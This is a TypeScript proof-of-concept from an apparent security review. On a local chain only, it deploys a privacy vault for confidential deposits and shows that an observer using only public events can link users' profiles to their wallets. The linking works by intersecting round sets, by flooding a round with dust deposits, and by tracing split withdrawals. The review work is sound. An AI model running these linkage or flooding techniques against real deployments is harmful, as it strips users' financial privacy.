// Phase 2 linkage PoC (FINDINGS P2-01, P2-02, P2-03). LOCAL node only: refuses any chain but 31337, and any node
// where account #0 has already sent a transaction (it deploys its own stack from contracts/artifacts, read-only).
//
//   cd services && npx tsx ../review/challenge/phase2/linkage.mts --port 8600
//
// Real contracts (CubraVault v2 with rounds, min 3, window 1 h) and the real Zama SDK flow (cleartext transport).
// Users behave as the app makes them: each profile claims the deposit rounds its wallet put money into
// (app/src/profile/store.ts noteDepositRound -> MoneyPhase2 ClaimStep), and "split withdrawal (same address)" pays
// the user's own wallet in several rounds (CONFIDENTIALITY §5).
// Then an OBSERVER that reads only public events links:
//   A. a profile to its wallet, by intersecting the depositor sets of the rounds the profile claimed;
//   B. a lone real depositor to its profile, when an attacker floods the round with 0-amount deposits (gas only);
//   C. a profile to the address it "split-withdraws" to, by intersecting the requester sets of the rounds that
//      paid that address.
// Exit 0 when every link the observer claims is correct (the PoC shows the leak).
import type { Address, Hex } from 'viem';
import { readFileSync } from 'node:fs';
import { createRequire } from 'node:module';
// viem lives in services/node_modules (this file sits outside services/): load it from there.
const { encodeAbiParameters, getAddress, parseEther } = createRequire(new URL('../../../services/package.json', import.meta.url))('viem') as typeof import('viem');
import { getNetwork, localAccount, publicClientFor, sdkFor, walletClientFor } from '../../../services/lib/network.ts';
import { send } from '../../../services/lib/tx.ts';
import { cTokenAbi, erc20Abi, vaultAbi } from '../../../services/lib/abi.ts';
import { PROFILE_MESSAGE, profileAccount, profileKeyFromSignature, withdrawalAccount } from '../../../services/lib/profile.ts';
import { rpc, warpTo } from '../../../services/dev/local.ts';

const net = getNetwork('local');
const pc = publicClientFor(net);
if ((await pc.getChainId()) !== 31337) throw new Error('local only');
if ((await pc.getTransactionCount({ address: localAccount(0).address })) !== 0) throw new Error('account #0 has sent transactions: not a fresh node of mine');

const art = (p: string) => JSON.parse(readFileSync(new URL(`../../../contracts/artifacts/contracts/${p}`, import.meta.url), 'utf8'));
const U = (n: number) => BigInt(Math.round(n * 1e6));
const admin = localAccount(0);
const relayer = localAccount(1); // stands in for the Cubra relayer: funds profiles, closes rounds, pays out
const adminW = walletClientFor(net, admin);
const relayerS = { publicClient: pc, walletClient: walletClientFor(net, relayer), account: relayer };
async function deploy(path: string, args: unknown[]): Promise<Address> {
  const a = art(path);
  const hash = await adminW.deployContract({ abi: a.abi, bytecode: a.bytecode, args, account: admin, chain: adminW.chain });
  return getAddress((await pc.waitForTransactionReceipt({ hash })).contractAddress!);
}
const usdcA = await deploy('mocks/USDCMock.sol/USDCMock.json', []);
const cusdcA = await deploy('mocks/CUSDCMock.sol/CUSDCMock.json', [usdcA]);
const vaultA = await deploy('CubraVault.sol/CubraVault.json', [cusdcA, admin.address, 3n, 3600n, 86400n]);
const marketsA = await deploy('CubraMarkets.sol/CubraMarkets.json', [
  { vault: vaultA, bondToken: usdcA, oracle: relayer.address, admin: admin.address, creatorBond: U(10), challengeBond: U(10), challengeWindow: 86400n, creatorDeadline: 172800n, feeBps: 0 },
]);
await send({ publicClient: pc, walletClient: adminW, account: admin }, { address: vaultA, abi: vaultAbi, functionName: 'bindMarkets', args: [marketsA] });
console.log(`deployed: vault ${vaultA}, cUSDC ${cusdcA} (min round 3, window 1 h)`);

type Actor = Awaited<ReturnType<typeof actor>>;
async function actor(name: string, account: ReturnType<typeof localAccount> | ReturnType<typeof profileAccount>) {
  const walletClient = walletClientFor(net, account as any);
  return { name, account, s: { publicClient: pc, walletClient, account: account as any }, sdk: await sdkFor(net, pc, walletClient) };
}
// Six honest users (wallet W_i, profile P_i from the wallet's signature, as the app derives it) and an attacker.
const users = await Promise.all(
  [2, 3, 4, 5, 6, 7].map(async (idx, k) => {
    const w = localAccount(idx);
    const key = profileKeyFromSignature(await w.signMessage({ message: PROFILE_MESSAGE }));
    return { n: k + 1, W: await actor(`W${k + 1}`, w), P: await actor(`P${k + 1}`, profileAccount(key)), key };
  }),
);
const attackers = await Promise.all([8, 9].map((idx, k) => actor(`A${k + 1}`, localAccount(idx))));
const label = new Map<string, string>();
for (const u of users) {
  label.set(u.W.account.address.toLowerCase(), u.W.name);
  label.set(u.P.account.address.toLowerCase(), u.P.name);
}
for (const a of attackers) label.set(a.account.address.toLowerCase(), a.name);
const L = (a: string) => label.get(a.toLowerCase()) ?? `${a.slice(0, 8)}…`;

// Money in: wallets mint and shield; profiles get gas from the "relayer".
for (const x of [...users.map((u) => u.W), ...attackers]) {
  await send(x.s, { address: usdcA, abi: erc20Abi, functionName: 'mint', args: [x.account.address, U(100)] });
  await x.sdk.createWrappedToken(cusdcA).shield(U(100));
}
for (const u of users) {
  const h = await relayerS.walletClient.sendTransaction({ account: relayer, chain: relayerS.walletClient.chain, to: u.P.account.address, value: parseEther('5') });
  await pc.waitForTransactionReceipt({ hash: h });
}

const depositFor = async (w: Actor, profile: Address, amount: bigint) => {
  const e = await w.sdk.encrypt({ values: [{ type: 'eaddress', value: profile }], contractAddress: vaultA, userAddress: cusdcA });
  const data = encodeAbiParameters([{ type: 'bytes32' }, { type: 'bytes' }], [e.encryptedValues[0] as Hex, e.inputProof]);
  await w.sdk.createToken(cusdcA).confidentialTransferAndCall(vaultA, amount, data);
};
const closeDeposit = async () => {
  const [, id] = (await pc.readContract({ address: vaultA, abi: vaultAbi, functionName: 'currentDepositRound' })) as readonly [boolean, bigint];
  const info = (await pc.readContract({ address: vaultA, abi: vaultAbi, functionName: 'depositRound', args: [id] })) as { openedAt: bigint };
  await warpTo(net.rpcUrl, pc, info.openedAt + 3601n);
  await send(relayerS, { address: vaultA, abi: vaultAbi, functionName: 'closeDepositRound' });
  return id;
};
const claim = (p: Actor, round: bigint) => send(p.s, { address: vaultA, abi: vaultAbi, functionName: 'claimDepositRound', args: [round] });

// ---- A. Two ordinary deposit rounds; P1 is funded twice by W1 (a top-up), as people do.
const u = users;
await depositFor(u[0].W, u[0].P.account.address, U(10));
await depositFor(u[1].W, u[1].P.account.address, U(20));
await depositFor(u[2].W, u[2].P.account.address, U(30));
const R0 = await closeDeposit();
for (const k of [0, 1, 2]) await claim(u[k].P, R0);
await depositFor(u[3].W, u[3].P.account.address, U(40));
await depositFor(u[0].W, u[0].P.account.address, U(5));
await depositFor(u[4].W, u[4].P.account.address, U(50));
const R1 = await closeDeposit();
for (const k of [4, 0, 3]) await claim(u[k].P, R1);

// ---- B. Flooding: the victim W6 deposits; the attacker adds two 1-micro-USDC deposits (gas only) and the round can close.
await depositFor(attackers[0], attackers[0].account.address, 1n);
await depositFor(u[5].W, u[5].P.account.address, U(12.345678));
await depositFor(attackers[1], attackers[1].account.address, 1n);
const R2 = await closeDeposit();
await claim(u[5].P, R2);

// ---- C. Split withdrawal to the same address: P1 pays its own wallet W1 in two withdrawal rounds (cUSDC mode),
// each time among other profiles paying their one-time addresses.
const withdraw = async (p: Actor, amount: bigint, dest: Address) => {
  const e = await p.sdk.encrypt({ values: [{ type: 'euint64', value: amount }, { type: 'eaddress', value: dest }], contractAddress: vaultA, userAddress: p.account.address });
  await send(p.s, { address: vaultA, abi: vaultAbi, functionName: 'requestWithdrawal', args: [e.encryptedValues[0], e.encryptedValues[1], false, e.inputProof] });
};
const closeWithdrawal = async () => {
  const [, id] = (await pc.readContract({ address: vaultA, abi: vaultAbi, functionName: 'currentWithdrawalRound', args: [false] })) as readonly [boolean, bigint];
  const info = (await pc.readContract({ address: vaultA, abi: vaultAbi, functionName: 'withdrawalRound', args: [id] })) as { openedAt: bigint };
  await warpTo(net.rpcUrl, pc, info.openedAt + 3601n);
  await send(relayerS, { address: vaultA, abi: vaultAbi, functionName: 'closeWithdrawalRound', args: [false] });
  return id;
};
const oneTime = (k: number, i: number) => withdrawalAccount(u[k].key, i).address;
const W1 = u[0].W.account.address;
await withdraw(u[1].P, U(3), oneTime(1, 0));
await withdraw(u[0].P, U(3), W1);
await withdraw(u[2].P, U(4), oneTime(2, 0));
const X0 = await closeWithdrawal();
for (const d of [oneTime(1, 0), W1, oneTime(2, 0)]) await send(relayerS, { address: vaultA, abi: vaultAbi, functionName: 'payOut', args: [X0, d] });
await withdraw(u[3].P, U(6), oneTime(3, 0));
await withdraw(u[4].P, U(7), oneTime(4, 0));
await withdraw(u[0].P, U(2), W1);
const X1 = await closeWithdrawal();
for (const d of [W1, oneTime(3, 0), oneTime(4, 0)]) await send(relayerS, { address: vaultA, abi: vaultAbi, functionName: 'payOut', args: [X1, d] });

// Sanity: the money really moved as users intended (decrypted by their owners).
const dec = async (a: Actor, h: Hex, c: Address) => (/^0x0+$/.test(h) ? 0n : BigInt(Object.values(await a.sdk.decryption.decryptValues([{ encryptedValue: h, contractAddress: c }]))[0] as any));
const p1Bal = await dec(u[0].P, (await pc.readContract({ address: vaultA, abi: vaultAbi, functionName: 'balanceOf', args: [u[0].P.account.address] })) as Hex, vaultA);
const w1C = await dec(u[0].W, (await pc.readContract({ address: cusdcA, abi: cTokenAbi, functionName: 'confidentialBalanceOf', args: [W1] })) as Hex, cusdcA);
const p6Bal = await dec(u[5].P, (await pc.readContract({ address: vaultA, abi: vaultAbi, functionName: 'balanceOf', args: [u[5].P.account.address] })) as Hex, vaultA);
console.log(`sanity: P1 vault balance ${p1Bal} (expect 10000000 = 10 + 5 - 3 - 2), W1 cUSDC ${w1C} (expect 90000000 = 100 - 10 - 5 + 3 + 2), P6 ${p6Bal} (expect 12345678)`);

// ================================================================ the observer: public events only
const logs = async (eventName: string) =>
  (await pc.getContractEvents({ address: vaultA, abi: vaultAbi, eventName: eventName as any, fromBlock: 0n })) as unknown as { args: Record<string, any> }[];
const by = (ls: { args: Record<string, any> }[], key: string, who: string) => {
  const m = new Map<bigint, Set<string>>();
  for (const l of ls) {
    const r = BigInt(l.args[key]);
    if (!m.has(r)) m.set(r, new Set());
    m.get(r)!.add(getAddress(l.args[who]));
  }
  return m;
};
const depositors = by(await logs('DepositedToRound'), 'round', 'wallet');
const claimers = by(await logs('DepositRoundClaimed'), 'round', 'profile');
const requesters = by(await logs('WithdrawalRequested'), 'round', 'profile');
const paid = by(await logs('PaidOut'), 'round', 'destination');
const inter = (sets: Set<string>[]) => sets.reduce((a, b) => new Set([...a].filter((x) => b.has(x))));
const truthWP = new Map(u.map((x) => [x.P.account.address, x.W.account.address]));
let ok = true;
const claim_ = (what: string, got: string | undefined, want: string) => {
  const good = got !== undefined && got.toLowerCase() === want.toLowerCase();
  ok &&= good;
  console.log(`${good ? 'LINKED' : 'MISSED'}  ${what}: ${got ? L(got) : '-'}${good ? ' (correct)' : ` (truth ${L(want)})`}`);
};

console.log('\nA. profile -> wallet, intersecting the depositors of every round the profile claimed');
const profileRounds = new Map<string, bigint[]>();
for (const [r, ps] of claimers) for (const p of ps) profileRounds.set(p, [...(profileRounds.get(p) ?? []), r]);
for (const [p, rs] of profileRounds) {
  const cand = inter(rs.map((r) => depositors.get(r) ?? new Set()));
  console.log(`  ${L(p)} claimed rounds ${rs.join(', ')} -> candidate wallets {${[...cand].map(L).join(', ')}}`);
  if (cand.size === 1 && truthWP.has(p as Address)) claim_(`  ${L(p)}`, [...cand][0], truthWP.get(p as Address)!);
}

console.log('\nB. flooding: the attacker removes its own wallets and profiles from round', R2.toString());
const mine = new Set(attackers.map((a) => a.account.address));
const realDep = [...(depositors.get(R2) ?? [])].filter((w) => !mine.has(w as Address));
const realClaim = [...(claimers.get(R2) ?? [])].filter((p) => !mine.has(p as Address));
console.log(`  round ${R2}: ${depositors.get(R2)?.size} depositors, real ones {${realDep.map(L).join(', ')}}; real claimers {${realClaim.map(L).join(', ')}}`);
if (realDep.length === 1 && realClaim.length === 1) claim_(`  ${L(realClaim[0])} -> wallet`, realDep[0], truthWP.get(realClaim[0] as Address)!);

console.log('\nC. payout address -> profile, intersecting the requesters of every round that paid the address');
const destRounds = new Map<string, bigint[]>();
for (const [r, ds] of paid) for (const d of ds) destRounds.set(d, [...(destRounds.get(d) ?? []), r]);
for (const [d, rs] of destRounds) {
  if (rs.length < 2) continue;
  const cand = inter(rs.map((r) => requesters.get(r) ?? new Set()));
  console.log(`  ${L(d)} was paid in withdrawal rounds ${rs.join(', ')} -> candidate profiles {${[...cand].map(L).join(', ')}}`);
  if (cand.size === 1) claim_(`  ${L(d)} <- profile`, [...cand][0], u[0].P.account.address);
}
for (const x of [...users.flatMap((y) => [y.W, y.P]), ...attackers]) x.sdk.terminate();
await rpc(net.rpcUrl, 'evm_mine', []);
console.log(ok ? '\nPoC: every link the observer drew from public events is correct.' : '\nPoC did not link everything.');
process.exit(ok ? 0 : 1);
